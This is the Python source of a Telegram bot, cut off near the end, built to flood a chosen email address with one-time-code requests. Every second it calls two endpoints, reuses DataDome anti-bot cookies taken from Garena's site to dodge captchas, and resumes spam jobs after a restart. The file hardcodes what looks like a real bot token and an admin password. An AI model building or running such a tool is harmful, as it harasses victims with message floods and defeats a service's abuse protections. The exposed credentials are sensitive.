import asyncio
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
import html
import json
import os
import re
from pathlib import Path
import threading
import time
from collections import deque
from dataclasses import dataclass, field

import requests
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry

from telegram import InlineKeyboardButton, InlineKeyboardMarkup, Update
from telegram.ext import (
    Application,
    CallbackQueryHandler,
    CommandHandler,
    ContextTypes,
    ConversationHandler,
    MessageHandler,
    filters,
)

# ==============================================================================
# CONFIGURATION (Edit these settings directly or via environment variables)
# ==============================================================================
TELEGRAM_BOT_TOKEN: str = os.environ.get("TELEGRAM_BOT_TOKEN", "9075974957:AAGXKJpu9sPuUWmlUllyepWJr8wi8syVxd8")
ADMIN_CHAT_ID: int = int(os.environ.get("ADMIN_CHAT_ID", "8482030053"))
ADMIN_PASSWORD: str = os.environ.get("ADMIN_PASSWORD", "Hellofuck")
# ==============================================================================

PORT: int = int(os.environ.get("PORT", "10000"))
USERS_FILE = Path("authorized_users.json")
JOBS_FILE = Path("running_jobs.json")

# Spam loop tuning
CYCLE_SECONDS = 1.0          # প্রতি রাউন্ড ১ সেকেন্ড
CONSOLE_EDIT_SECONDS = 2.5   # লাইভ কনসোল রিফ্রেশ
COOKIE_TTL = 900             # ক্যাপচা কমাতে কুকি রিইউজ (১৫ মিনিট)
CAPTCHA_COOLDOWN = 120       # ক্যাপচা নোটিফিকেশন স্প্যাম আটকায়
LOG_KEEP = 60

# Conversation states
(
    OTP_MODE_STATE,
    OTP_EMAIL_STATE,
    OTP_SPAM_EMAIL_STATE,
    ADMIN_PANEL_PASS_STATE,
    ADMIN_USER_ID_STATE,
    ADMIN_ADD_PASS_STATE,
    ADMIN_CONFIRM_NEW_STATE,
    ADMIN_CHAT_ID_STATE,
    ADMIN_DELETE_ONE_STATE,
    ADMIN_DELETE_ALL_CONFIRM_STATE,
) = range(10)

UA = "Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0"
ORIGIN = "https://killersharmabot.github.io"
DD_URL = "https://datadome.garena.com/js/"
DD_DATA = (
    "jsType=le&eventCounters=%7B%22mousemove%22%3A1%2C%22click%22%3A1%2C%22keydown%22%3A11%7D"
    "&ddk=AE3F04AD3F0D3A462481A337485081"
    "&Referer=https%3A%2F%2Fsso.garena.com%2Funiversal%2Fregister%3Flocale%3Den-IND"
    "&request=%2Funiversal%2Fregister%3Flocale%3Den-IND&responsePage=origin&ddv=5.7.0"
)

# Strictly isolated endpoint mapping:
# In-Game OTP -> /x2m5
# Single Unsubscribe OTP -> /x2m4
ENDPOINTS = {
    "ingame": ("🎮 In-Game OTP", "https://sso.killersharmabot.online/x2m5"),
    "unsub": ("📩 Single Unsubscribe OTP", "https://sso.killersharmabot.online/x2m4"),
}
INGAME_LABEL, INGAME_URL = ENDPOINTS["ingame"]
UNSUB_LABEL, UNSUB_URL = ENDPOINTS["unsub"]

CAPTCHA_EVENTS: dict[int, asyncio.Event] = {}
STATE_LOCK = asyncio.Lock()

# persistent http session -> connection reuse, কম ক্যাপচা
SESSION = requests.Session()
SESSION.headers.update({
    "User-Agent": UA,
    "Accept-Language": "en-US,en;q=0.9",
    "Connection": "keep-alive",
})
SESSION.mount("https://", HTTPAdapter(
    max_retries=Retry(total=1, backoff_factor=0.2, status_forcelist=[502, 503, 504]),
    pool_connections=10, pool_maxsize=10,
))

COOKIE_CACHE: dict = {"value": None, "ts": 0.0}
COOKIE_LOCK = asyncio.Lock()
JOBS: dict[int, "Job"] = {}


class KeepAliveHandler(BaseHTTPRequestHandler):
    def do_GET(self) -> None:
        body = b'{"status":"ok","service":"0x5a-otp-bot"}'
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_HEAD(self) -> None:
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.end_headers()

    def log_message(self, format: str, *args) -> None:
        return


def start_keepalive_server(port: int) -> None:
    server = ThreadingHTTPServer(("0.0.0.0", port), KeepAliveHandler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()


def load_authorized_users() -> set[int]:
    users = {ADMIN_CHAT_ID}
    if USERS_FILE.exists():
        try:
            data = json.loads(USERS_FILE.read_text(encoding="utf-8"))
            if isinstance(data, list):
                for item in data:
                    if isinstance(item, int) and item > 0:
                        users.add(item)
        except Exception:
            pass
    return users


def save_authorized_users(users: set[int]) -> None:
    users.add(ADMIN_CHAT_ID)
    USERS_FILE.write_text(json.dumps(sorted(users), indent=2), encoding="utf-8")


AUTHORIZED_USERS: set[int] = load_authorized_users()


def is_admin(chat_id: int | None) -> bool:
    return chat_id is not None and chat_id == ADMIN_CHAT_ID


def is_authorized(chat_id: int | None) -> bool:
    return chat_id is not None and (chat_id in AUTHORIZED_USERS or chat_id == ADMIN_CHAT_ID)


def parse_positive_int(raw: str) -> int | None:
    cleaned = raw.strip()
    if not re.fullmatch(r"\d{4,20}", cleaned):
        return None
    val = int(cleaned)
    return val if val > 0 else None


def is_valid_email(email: str) -> bool:
    return bool(re.fullmatch(r"[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}", email.strip()))


def fetch_dd_cookie() -> str:
    headers = {
        "Accept": "*/*",
        "Content-Type": "application/x-www-form-urlencoded",
    }
    resp = SESSION.post(DD_URL, headers=headers, data=DD_DATA, timeout=20)
    resp.raise_for_status()
    text = resp.text

    match = re.search(r"datadome=([^;&\"\s]+)", text)
    if not match:
        match = re.search(r'"cookie"\s*:\s*"[^"]*datadome=([^;&\"\s]+)', text)
    if not match:
        raise RuntimeError("Failed to extract datadome cookie")
    return match.group(1)


def send_otp_request(endpoint: str, email: str, dd_cookie: str) -> dict:
    headers = {
        "Accept": "application/json, text/plain, */*",
        "Origin": ORIGIN,
        "Referer": f"{ORIGIN}/",
        "Sec-Fetch-Dest": "empty",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Site": "cross-site",
        "Content-Type": "application/x-www-form-urlencoded",
    }
    payload = {"email": email, "datadome": dd_cookie}
    resp = SESSION.post(endpoint, headers=headers, data=payload, timeout=15)
    resp.raise_for_status()
    return resp.json()


async def get_cookie(force: bool = False) -> str:
    async with COOKIE_LOCK:
        now = time.time()
        if not force and COOKIE_CACHE["value"] and now - COOKIE_CACHE["ts"] < COOKIE_TTL:
            return COOKIE_CACHE["value"]
        value = await asyncio.to_thread(fetch_dd_cookie)
        COOKIE_CACHE["value"] = value
        COOKIE_CACHE["ts"] = now
        return value


# ==============================================================================
# SPAM JOB MODEL
# ==============================================================================
@dataclass
class Job:
    chat_id: int
    email: str
    started_at: float
    cycles: int = 0
    delivered: int = 0
    captcha: int = 0
    failed: int = 0
    log: deque = field(default_factory=lambda: deque(maxlen=LOG_KEEP))
    last_captcha_notice: float = 0.0
    task: asyncio.Task | None = None
    console_task: asyncio.Task | None = None
    console_id: int | None = None


def save_jobs() -> None:
    data = [{"chat_id": j.chat_id, "email": j.email} for j in JOBS.values()]
    JOBS_FILE.write_text(json.dumps(data, indent=2), encoding="utf-8")


def fmt_duration(seconds: float) -> str:
    seconds = int(seconds)
    d, rem = divmod(seconds, 86400)
    h, rem = divmod(rem, 3600)
    m, s = divmod(rem, 60)
    if d:
        return f"{d}d {h}h {m}m {s}s"
    if h:
        return f"{h}h {m}m {s}s"
    return f"{m}m {s}s"


def render_console(job: Job) -> str:
    lines = [
        "🔥 <b>OTP SPAM LOOP</b>",
        f"📧 {html.escape(job.email)}",
        f"⏱ Uptime: {fmt_duration(time.time() - job.started_at)}",
        f"🔁 Round: {job.cycles}  (1s interval, both endpoints)",
        f"✅ Delivered: {job.delivered}   🧩 Captcha: {job.captcha}   ❌ Fail: {job.failed}",
        "",
        "<b>Recent</b>",
    ]
    for ts, label, mark, snippet in list(job.log)[-12:]:
        stamp = time.strftime("%H:%M:%S", time.localtime(ts))
        lines.append(f"<code>{stamp}</code> {label} {mark} {html.escape(snippet)}")
    if not job.log:
        lines.append("<i>waiting for first round...</i>")
    text = "\n".join(lines)
    return text if len(text) <= 3900 else text[:3900] + "\n…"


def record(job: Job, label: str, result) -> None:
    ts = time.time()
    if isinstance(result, Exception):
        job.failed += 1
        job.log.append((ts, label, "❌", str(result)[:120]))
        return
    if result.get("clear_datadome") is True:
        job.captcha += 1
        job.log.append((ts, label, "🧩", "captcha challenge"))
        return
    if result.get("error") or result.get("success") is False:
        job.failed += 1
        job.log.append((ts, label, "❌", json.dumps(result, ensure_ascii=False)[:120]))
        return
    job.delivered += 1
    job.log.append((ts, label, "✅", json.dumps(result, ensure_ascii=False)[:120]))


async def notify_captcha(app: Application, job: Job, url: str) -> None:
    if time.time() - job.last_captcha_notice < CAPTCHA_COOLDOWN:
        return
    job.last_captcha_notice = time.time()
    kb = InlineKeyboardMarkup([[InlineKeyboardButton("🧩 Open CAPTCHA", url=url)]])
    try:
        await app.bot.send_message(
            job.chat_id,
            "🧩 Captcha detected. Loop is still running — solve it if needed.",
            reply_markup=kb,
        )
    except Exception:
        pass


async def console_loop(app: Application, job: Job) -> None:
    try:
        msg = await app.bot.send_message(job.chat_id, render_console(job), parse_mode="HTML")
        job.console_id = msg.message_id
    except Exception:
        job.console_id = None
    while True:
        await asyncio.sleep(CONSOLE_EDIT_SECONDS)
        if job.console_id is None:
            continue
        try:
            await app.bot.edit_message_text(
                render_console(job), chat_id=job.chat_id,
                message_id=job.console_id, parse_mode="HTML",
            )
        except Exception:
            pass


async def job_loop(app: Application, job: Job) -> None:
    job.console_task = asyncio.create_task(console_loop(app, job))
    try:
        while True:
            started = time.monotonic()
            job.cycles += 1
            try:
                cookie = await get_cookie()
                results = await asyncio.gather(
                    asyncio.to_thread(send_otp_request, INGAME_URL, job.email, cookie),
                    asyncio.to_thread(send_otp_request, UNSUB_URL, job.email, cookie),
                    return_exceptions=True,
                )
                record(job, INGAME_LABEL, results[0])
                record(job, UNSUB_LABEL, results[1])

                for res in results:
                    if isinstance(res, dict) and res.get("clear_datadome") is True:
                        await get_cookie(force=True)
                        if res.get("url"):
                            await notify_captcha(app, job, res["url"])
                        break
            except Exception as exc:
                job.failed += 1
                job.log.append((time.time(), "⚙️", "❌", f"cycle: {exc}"[:120]))
                try:
                    await get_cookie(force=True)
                except Exception:
                    pass

            elapsed = time.monotonic() - started
            await asyncio.sleep(max(0.0, CYCLE_SECONDS - elapsed))
    except asyncio.CancelledError:
        raise
    finally:
        if job.console_task:
            job.console_task.cancel()


def spawn_job(app: Application, chat_id: int, email: str) -> Job:
    job = Job(chat_id=chat_id, email=email, started_at=time.time())
    JOBS[chat_id] = job
    job.task = asyncio.create_task(job_loop(app, job))
    save_jobs()
    return job


# ==============================================================================
# KEYBOARDS
# ==============================================================================
def otp_menu_keyboard(include_admin: bool = False) -> InlineKeyboardMarkup:
    rows = [
        [InlineKeyboardButton("🎮 In-Game OTP", callback_data="otp:ingame")],
        [InlineKeyboardButton("📩 Single Unsubscribe OTP", callback_data="otp:unsub")],
        [InlineKeyboardButton("🔥 OTP Spam (1s loop)", callback_data="otp:spam")],
    ]
    if include_admin:
        rows.append([InlineKeyboardButton("👑 Admin Panel", callback_data="admin:auth_prompt")])
    return InlineKeyboardMarkup(rows)


def admin_panel_keyboard() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("➕ Add New User", callback_data="admin:add_user")],
        [InlineKeyboardButton("🗑️ Delete One User", callback_data="admin:del_one")],
        [InlineKeyboardButton("💣 Delete All Users", callback_data="admin:del_all")],
        [InlineKeyboardButton("📋 Authorized Count", callback_data="admin:stats")],
        [InlineKeyboardButton("🎮 Main OTP Menu", callback_data="admin:main_menu")],
    ])


async def deny_access(update: Update) -> None:
    msg = "🚫 Access Denied. You are not authorized to use this bot."
    if update.callback_query:
        await update.callback_query.answer("Access denied", show_alert=True)
        if update.callback_query.message:
            await update.callback_query.message.reply_text(msg)
    elif update.message:
        await update.message.reply_text(msg)


async def deny_admin(update: Update) -> None:
    msg = "⛔ Admin access restricted to the authorized administrator only."
    if update.callback_query:
        await update.callback_query.answer("Admin only", show_alert=True)
        if update.callback_query.message:
            await update.callback_query.message.reply_text(msg)
    elif update.message:
        await update.message.reply_text(msg)


# ==============================================================================
# MAIN FLOW
# ==============================================================================
async def start_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    chat_id = update.effective_chat.id if update.effective_chat else None
    if not is_authorized(chat_id):
        await deny_access(update)
        return ConversationHandler.END

    context.user_data.clear()
    note = ""
    if chat_id in JOBS:
        note = f"\n\n🔥 Spam loop running for {JOBS[chat_id].email} — /stop to stop."
    await update.message.reply_text(
        "🤖 *OTP Dispatch Console*\nSelect an OTP option below:" + note,
        parse_mode="Markdown",
        reply_markup=otp_menu_keyboard(include_admin=is_admin(chat_id)),
    )
    return OTP_MODE_STATE


async def admin_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    chat_id = update.effective_chat.id if update.effective_chat else None
    if not is_admin(chat_id):
        await deny_admin(update)
        return ConversationHandler.END

    context.user_data.clear()
    context.user_data["admin_authenticated"] = False
    await update.message.reply_text(
        "🔐 *Admin Authentication Required*\nEnter the admin password to unlock the Admin Panel:",
        parse_mode="Markdown",
    )
    return ADMIN_PANEL_PASS_STATE


async def admin_auth_prompt_callback(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    query = update.callback_query
    chat_id = update.effective_chat.id if update.effective_chat else None
    if not is_admin(chat_id):
        await deny_admin(update)
        return ConversationHandler.END

    await query.answer()
    context.user_data.clear()
    context.user_data["admin_authenticated"] = False
    await query.edit_message_text(
        "🔐 *Admin Authentication Required*\nEnter the admin password to access Admin Panel controls:",
        parse_mode="Markdown",
    )
    return ADMIN_PANEL_PASS_STATE


async def admin_verify_panel_password(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    chat_id = update.effective_chat.id if update.effective_chat else None
    if not is_admin(chat_id):
        await deny_admin(update)
        return ConversationHandler.END

    entered = (update.message.text or "").strip()
    if entered != ADMIN_PASSWORD:
        context.user_data.clear()
        await update.message.reply_text(
            "❌ Wrong admin password. Returning to OTP menu.",
            reply_markup=otp_menu_keyboard(include_admin=True),
        )
        return OTP_MODE_STATE

    context.user_data["admin_authenticated"] = True
    await update.message.reply_text(
        "🔓 *Admin Panel Unlocked*\nSelect an operation:",
        parse_mode="Markdown",
        reply_markup=admin_panel_keyboard(),
    )
    return ConversationHandler.END


def ensure_panel_unlocked(context: ContextTypes.DEFAULT_TYPE) -> bool:
    return bool(context.user_data.get("admin_authenticated"))


async def admin_callback_router(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    query = update.callback_query
    chat_id = update.effective_chat.id if update.effective_chat else None
    if not is_admin(chat_id):
        await deny_admin(update)
        return ConversationHandler.END

    if not ensure_panel_unlocked(context):
        await query.answer("Password required", show_alert=True)
        await query.message.reply_text(
            "🔐 Session locked. Enter the admin password to open Admin Panel:",
            parse_mode="Markdown",
        )
        return ADMIN_PANEL_PASS_STATE

    await query.answer()
    action = query.data

    if action == "admin:open":
        await query.edit_message_text(
            "👑 *Admin Panel*\nSelect an operation:",
            parse_mode="Markdown",
            reply_markup=admin_panel_keyboard(),
        )
        return ConversationHandler.END

    if action == "admin:stats":
        async with STATE_LOCK:
            total_all = len(AUTHORIZED_USERS)
            added_users = sorted(u for u in AUTHORIZED_USERS if u != ADMIN_CHAT_ID)
        preview = ", ".join(f"`{u}`" for u in added_users[:15]) if added_users else "_None_"
        if len(added_users) > 15:
            preview += f" (+{len(added_users) - 15} more)"
        await query.edit_message_text(
            f"📊 *Authorized Summary*\n"
            f"• Total Authorized (incl. Admin): `{total_all}`\n"
            f"• Added Users (`{len(added_users)}`): {preview}\n"
            f"• Admin ID: `{ADMIN_CHAT_ID}`\n"
            f"• Active Spam Loops: `{len(JOBS)}`",
            parse_mode="Markdown",
            reply_markup=admin_panel_keyboard(),
        )
        return ConversationHandler.END

    if action == "admin:main_menu":
        context.user_data["admin_authenticated"] = False
        await query.edit_message_text(
            "🤖 *OTP Dispatch Console*\nSelect an OTP option below:",
            parse_mode="Markdown",
            reply_markup=otp_menu_keyboard(include_admin=True),
        )
        return OTP_MODE_STATE

    if action == "admin:add_user":
        await query.edit_message_text(
            "➕ *Add New User — Step 1/4*\nEnter the target user's numeric *Telegram ID*:",
            parse_mode="Markdown",
        )
        return ADMIN_USER_ID_STATE

    if action == "admin:del_one":
        async with STATE_LOCK:
            added_users = sorted(u for u in AUTHORIZED_USERS if u != ADMIN_CHAT_ID)
        if not added_users:
            await query.edit_message_text(
                f"ℹ️ No added users to delete. Admin account (`{ADMIN_CHAT_ID}`) is protected.",
                parse_mode="Markdown",
                reply_markup=admin_panel_keyboard(),
            )
            return ConversationHandler.END

        user_list_str = "\n".join(f"• `{u}`" for u in added_users)
        await query.edit_message_text(
            f"🗑️ *Delete One User*\nCurrent added users:\n{user_list_str}\n\n"
            f"Send the numeric *Chat ID / Telegram ID* to remove:",
            parse_mode="Markdown",
        )
        return ADMIN_DELETE_ONE_STATE

    if action == "admin:del_all":
        async with STATE_LOCK:
            count_added = len([u for u in AUTHORIZED_USERS if u != ADMIN_CHAT_ID])
        if count_added == 0:
            await query.edit_message_text(
                "ℹ️ There are currently `0` added users to delete.",
                parse_mode="Markdown",
                reply_markup=admin_panel_keyboard(),
            )
            return ConversationHandler.END

        confirm_kb = InlineKeyboardMarkup([
            [InlineKeyboardButton(f"💣 Confirm Delete All ({count_added})", callback_data="admin:del_all_yes")],
            [InlineKeyboardButton("↩️ Cancel", callback_data="admin:open")],
        ])
        await query.edit_message_text(
            f"⚠️ *Delete All Added Users?*\n"
            f"This will revoke access for `{count_added}` added user(s) while keeping Admin `{ADMIN_CHAT_ID}`.",
            parse_mode="Markdown",
            reply_markup=confirm_kb,
        )
        return ADMIN_DELETE_ALL_CONFIRM_STATE

    return ConversationHandler.END


async def admin_receive_user_id(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    chat_id = update.effective_chat.id if update.effective_chat else None
    if not is_admin(chat_id):
        await deny_admin(update)
        return ConversationHandler.END
    if not ensure_panel_unlocked(context):
        await update.message.reply_text("🔐 Enter admin password first:")
        return ADMIN_PANEL_PASS_STATE

    target_user_id = parse_positive_int(update.message.text or "")
    if target_user_id is None:
        await update.message.reply_text(
            "⚠️ Invalid Telegram ID. Send a valid positive numeric Telegram ID:"
        )
        return ADMIN_USER_ID_STATE

    context.user_data["pending_tg_user_id"] = target_user_id
    await update.message.reply_text(
        f"✅ Telegram ID `{target_user_id}` verified.\n🔐 *Step 2/4:* Enter the authorization password:",
        parse_mode="Markdown",
    )
    return ADMIN_ADD_PASS_STATE


async def admin_receive_add_password(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    chat_id = update.effective_chat.id if update.effective_chat else None
    if not is_admin(chat_id):
        await deny_admin(update)
        return ConversationHandler.END
    if not ensure_panel_unlocked(context):
        await update.message.reply_text("🔐 Enter admin password first:")
        return ADMIN_PANEL_PASS_STATE

    entered_password = (update.message.text or "").strip()
    if entered_password != ADMIN_PASSWORD:
        context.user_data.pop("pending_tg_user_id", None)
        await update.message.reply_text(
            "❌ Invalid authorization password. User creation aborted.",
            reply_markup=admin_panel_keyboard(),
        )
        return ConversationHandler.END

    target_user_id = context.user_data.get("pending_tg_user_id")
    confirm_kb = InlineKeyboardMarkup([
        [InlineKeyboardButton("🆕 New", callback_data="admin:confirm_new")],
        [InlineKeyboardButton("❌ Cancel", callback_data="admin:open")],
    ])
    await update.message.reply_text(
        f"🔓 Password verified for Telegram ID `{target_user_id}`.\nClick *New* to proceed:",
        parse_mode="Markdown",
        reply_markup=confirm_kb,
    )
    return ADMIN_CONFIRM_NEW_STATE


async def admin_confirm_new(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    query = update.callback_query
    chat_id = update.effective_chat.id if update.effective_chat else None
    if not is_admin(chat_id):
        await deny_admin(update)
        return ConversationHandler.END
    if not ensure_panel_unlocked(context):
        await query.answer("Password required", show_alert=True)
        return ADMIN_PANEL_PASS_STATE

    await query.answer()
    if query.data == "admin:open":
        context.user_data.pop("pending_tg_user_id", None)
        await query.edit_message_text(
            "👑 *Admin Panel*",
            parse_mode="Markdown",
            reply_markup=admin_panel_keyboard(),
        )
        return ConversationHandler.END

    await query.edit_message_text(
        "💬 *Step 4/4:* Enter the new user's numeric *Telegram Chat ID*:",
        parse_mode="Markdown",
    )
    return ADMIN_CHAT_ID_STATE


async def admin_receive_chat_id(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    chat_id = update.effective_chat.id if update.effective_chat else None
    if not is_admin(chat_id):
        await deny_admin(update)
        return ConversationHandler.END
    if not ensure_panel_unlocked(context):
        await update.message.reply_text("🔐 Enter admin password first:")
        return ADMIN_PANEL_PASS_STATE

    new_chat_id = parse_positive_int(update.message.text or "")
    if new_chat_id is None:
        await update.message.reply_text(
            "⚠️ Invalid Telegram Chat ID. Send a valid positive numeric Chat ID:"
        )
        return ADMIN_CHAT_ID_STATE

    async with STATE_LOCK:
        AUTHORIZED_USERS.add(new_chat_id)
        save_authorized_users(AUTHORIZED_USERS)

    tg_user_id = context.user_data.pop("pending_tg_user_id", new_chat_id)
    await update.message.reply_text(
        f"✅ *User Authorized*\n• Telegram ID: `{tg_user_id}`\n• Chat ID: `{new_chat_id}`",
        parse_mode="Markdown",
        reply_markup=admin_panel_keyboard(),
    )
    return ConversationHandler.END


async def admin_delete_one_user(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    chat_id = update.effective_chat.id if update.effective_chat else None
    if not is_admin(chat_id):
        await deny_admin(update)
        return ConversationHandler.END
    if not ensure_panel_unlocked(context):
        await update.message.reply_text("🔐 Enter admin password first:")
        return ADMIN_PANEL_PASS_STATE

    target_id = parse_positive_int(update.message.text or "")
    if target_id is None:
        await update.message.reply_text(
            "⚠️ Invalid ID format. Send a valid positive numeric ID to delete:"
        )
        return ADMIN_DELETE_ONE_STATE

    if target_id == ADMIN_CHAT_ID:
        await update.message.reply_text(
            "⛔ Cannot delete the primary Admin Chat ID.",
            reply_markup=admin_panel_keyboard(),
        )
        return ConversationHandler.END

    async with STATE_LOCK:
        existed = target_id in AUTHORIZED_USERS
        if existed:
            AUTHORIZED_USERS.discard(target_id)
            save_authorized_users(AUTHORIZED_USERS)

    if existed:
        msg = f"🗑️ Removed user `{target_id}` from authorized list."
    else:
        msg = f"ℹ️ ID `{target_id}` was not in the authorized user list."

    await update.message.reply_text(
        msg,
        parse_mode="Markdown",
        reply_markup=admin_panel_keyboard(),
    )
    return ConversationHandler.END


async def admin_delete_all_confirm(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    query = update.callback_query
    chat_id = update.effective_chat.id if update.effective_chat else None
    if not is_admin(chat_id):
        await deny_admin(update)
        return ConversationHandler.END
    if not ensure_panel_unlocked(context):
        await query.answer("Password required", show_alert=True)
        return ADMIN_PANEL_PASS_STATE

    await query.answer()
    if query.data == "admin:open":
        await query.edit_message_text(
            "👑 *Admin Panel*\nDelete-all cancelled.",
            parse_mode="Markdown",
            reply_markup=admin_panel_keyboard(),
        )
        return ConversationHandler.END

    async with STATE_LOCK:
        removed_count = len([u for u in AUTHORIZED_USERS if u != ADMIN_CHAT_ID])
        AUTHORIZED_USERS.clear()
        AUTHORIZED_USERS.add(ADMIN_CHAT_ID)
        save_authorized_users(AUTHORIZED_USERS)

    await query.edit_message_text(
        f"💣 *All Added Users Deleted*\nRemoved `{removed_count}` user(s). Admin `{ADMIN_CHAT_ID}` retained.",
        parse_mode="Markdown",
        reply_markup=admin_panel_keyboard(),
    )
    return ConversationHandler.END


async def otp_select_mode(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    query = update.callback_query
    chat_id = update.effective_chat.id if update.effective_chat else None
    if not is_authorized(chat_id):
        await deny_access(update)
        return ConversationHandler.END

    await query.answer()
    _, mode_key = query.data.split(":", 1)

    if mode_key == "spam":
        context.user_data.clear()
        if chat_id in JOBS:
            await query.message.reply_text(
                f"⚠️ Spam loop already running for {JOBS[chat_id].email}. Send /stop first."
            )
            return ConversationHandler.END
        await query.edit_message_text("🔥 OTP Spam selected.")
        await query.message.reply_text(
            "✉️ Enter target Gmail address.\n"
            "Every 1 second BOTH In-Game + Unsubscribe OTP will be requested,\n"
            "and it keeps running until /stop.",
        )
        return OTP_SPAM_EMAIL_STATE

    label, endpoint = ENDPOINTS[mode_key]
    context.user_data["otp_mode"] = mode_key
    context.user_data["otp_label"] = label
    context.user_data["otp_endpoint"] = endpoint

    await query.edit_message_text(f"{label} selected.")
    await query.message.reply_text("✉️ Enter target Gmail address (e.g., example@gmail.com):")
    return OTP_EMAIL_STATE


async def otp_receive_email_and_run(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    chat_id = update.effective_chat.id if update.effective_chat else None
    if not is_authorized(chat_id):
        await deny_access(update)
        return ConversationHandler.END

    email = (update.message.text or "").strip().lower()
    if not is_valid_email(email):
        await update.message.reply_text(
            "⚠️ Invalid email address. Enter a valid Gmail address (e.g., example@gmail.com):"
        )
        return OTP_EMAIL_STATE

    endpoint = context.user_data.get("otp_endpoint")
    label = context.user_data.get("otp_label")
    if not endpoint or not label:
        await update.message.reply_text(
            "⚠️ Session expired. Use /start to pick an OTP option.",
            reply_markup=otp_menu_keyboard(include_admin=is_admin(chat_id)),
        )
        return OTP_MODE_STATE

    user_id = update.effective_user.id
    await update.message.reply_text(f"🚀 Executing {label} for `{email}`...", parse_mode="Markdown")

    try:
        dd_cookie = await get_cookie()
        result = await asyncio.to_thread(send_otp_request, endpoint, email, dd_cookie)
    except Exception as exc:
        await update.message.reply_text(f"❌ Request failed: {exc}")
        return ConversationHandler.END

    if result.get("clear_datadome") is True and result.get("url"):
        captcha_url = result["url"]
        ev = asyncio.Event()
        CAPTCHA_EVENTS[user_id] = ev

        captcha_kb = InlineKeyboardMarkup([
            [InlineKeyboardButton("🧩 Open CAPTCHA", url=captcha_url)],
            [InlineKeyboardButton("✅ Solved -> Resume", callback_data="captcha:solved")],
        ])
        await update.message.reply_text(
            "🧩 *CAPTCHA Required*\nSolve the challenge in the browser link, then tap *Solved -> Resume*.",
            parse_mode="Markdown",
            reply_markup=captcha_kb,
        )

        await ev.wait()
        CAPTCHA_EVENTS.pop(user_id, None)

        await update.message.reply_text("🔄 Resuming execution with fresh cookie...")
        try:
            dd_cookie = await get_cookie(force=True)
            result = await asyncio.to_thread(send_otp_request, endpoint, email, dd_cookie)
        except Exception as exc:
            await update.message.reply_text(f"❌ Retry failed: {exc}")
            return ConversationHandler.END

    await update.message.reply_text(
        f"📦 *Result ({label}):*\n`{result}`",
        parse_mode="Markdown",
        reply_markup=otp_menu_keyboard(include_admin=is_admin(chat_id)),
    )
    return ConversationHandler.END


async def spam_receive_email(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    chat_id = update.effective_chat.id if update.effective_chat else None
    if not is_authorized(chat_id):
        await deny_access(update)
        return ConversationHandler.END

    email = (update.message.text or "").strip().lower()
    if not is_valid_email(email):
        await update.message.reply_text("⚠️ Invalid email. Send a valid Gmail address:")
        return OTP_SPAM_EMAIL_STATE

    if chat_id in JOBS:
        await update.message.reply_text(
            f"⚠️ Spam loop already running for {JOBS[chat_id].email}. Send /stop first."
        )
        return ConversationHandler.END

    await update.message.reply_text(f"🚀 Spam loop started for {email}\n/stop to stop — /status to check")
    spawn_job(context.application, chat_id, email)
    return ConversationHandler.END


async def stop_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    chat_id = update.effective_chat.id if update.effective_chat else None
    if not is_authorized(chat_id):
        await deny_access(update)
        return

    job = JOBS.pop(chat_id, None)
    if not job:
        await update.message.reply_text("ℹ️ No spam loop running.")
        return

    if job.task:
        job.task.cancel()
        await asyncio.gather(job.task, return_exceptions=True)
    if job.console_task:
        job.console_task.cancel()
        await asyncio.gather(job.console_task, return_exceptions=True)
    save_jobs()

    await update.message.reply_text(
        f"⏹ Spam stopped.\n📧 {job.email}\n"
        f"⏱ Ran: {fmt_duration(time.time() - job.started_at)}\n"
        f"🔁 Rounds: {job.cycles}  ✅ {job.delivered}  🧩 {job.captcha}  ❌ {job.failed}",
    )


async def status_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    chat_id = update.effective_chat.id if update.effective_chat else None
    if not is_authorized(chat_id):
        await deny_access(update)
        return
    job = JOBS.get(chat_id)
    if not job:
        await update.message.reply_text("ℹ️ No spam loop running.")
        return
    await update.message.reply_text(render_console(job), parse_mode="HTML")


async def captcha_solved_callback(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    query = update.callback_query
    chat_id = update.effective_chat.id if update.effective_chat else None
    if not is_authorized(chat_id):
        await deny_access(update)
        return

    await query.answer("Resuming...")
    user_id = update.effective_user.id
    ev = CAPTCHA_EVENTS.get(user_id)
    if ev:
        ev.set()
    await query.edit_message_reply_markup(reply_markup=None)


async def unauthorized_message_guard(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    chat_id = update.effective_chat.id if update.effective_chat else None
    if not is_authorized(chat_id):
        await deny_access(update)


# ==============================================================================
# STARTUP
# ==============================================================================
async def on_startup(app: Application) -> None:
    save_authorized_users(AUTHORIZED_USERS)
    try:
        await get_cookie()
    except Exception:
        pass

    if JOBS_FILE.exists():
        try:
            saved = json.loads(JOBS_FILE.read_text(encoding="utf-8"))
        except Exception:
            saved = []
        for item in saved:
            chat_id = item.get("chat_id")
            email = item.get("email")
            if isinstance(chat_id, int) and isinstance(email, str) and chat_id not in JOBS:
                spawn_job(app, chat_id, email)
                try:
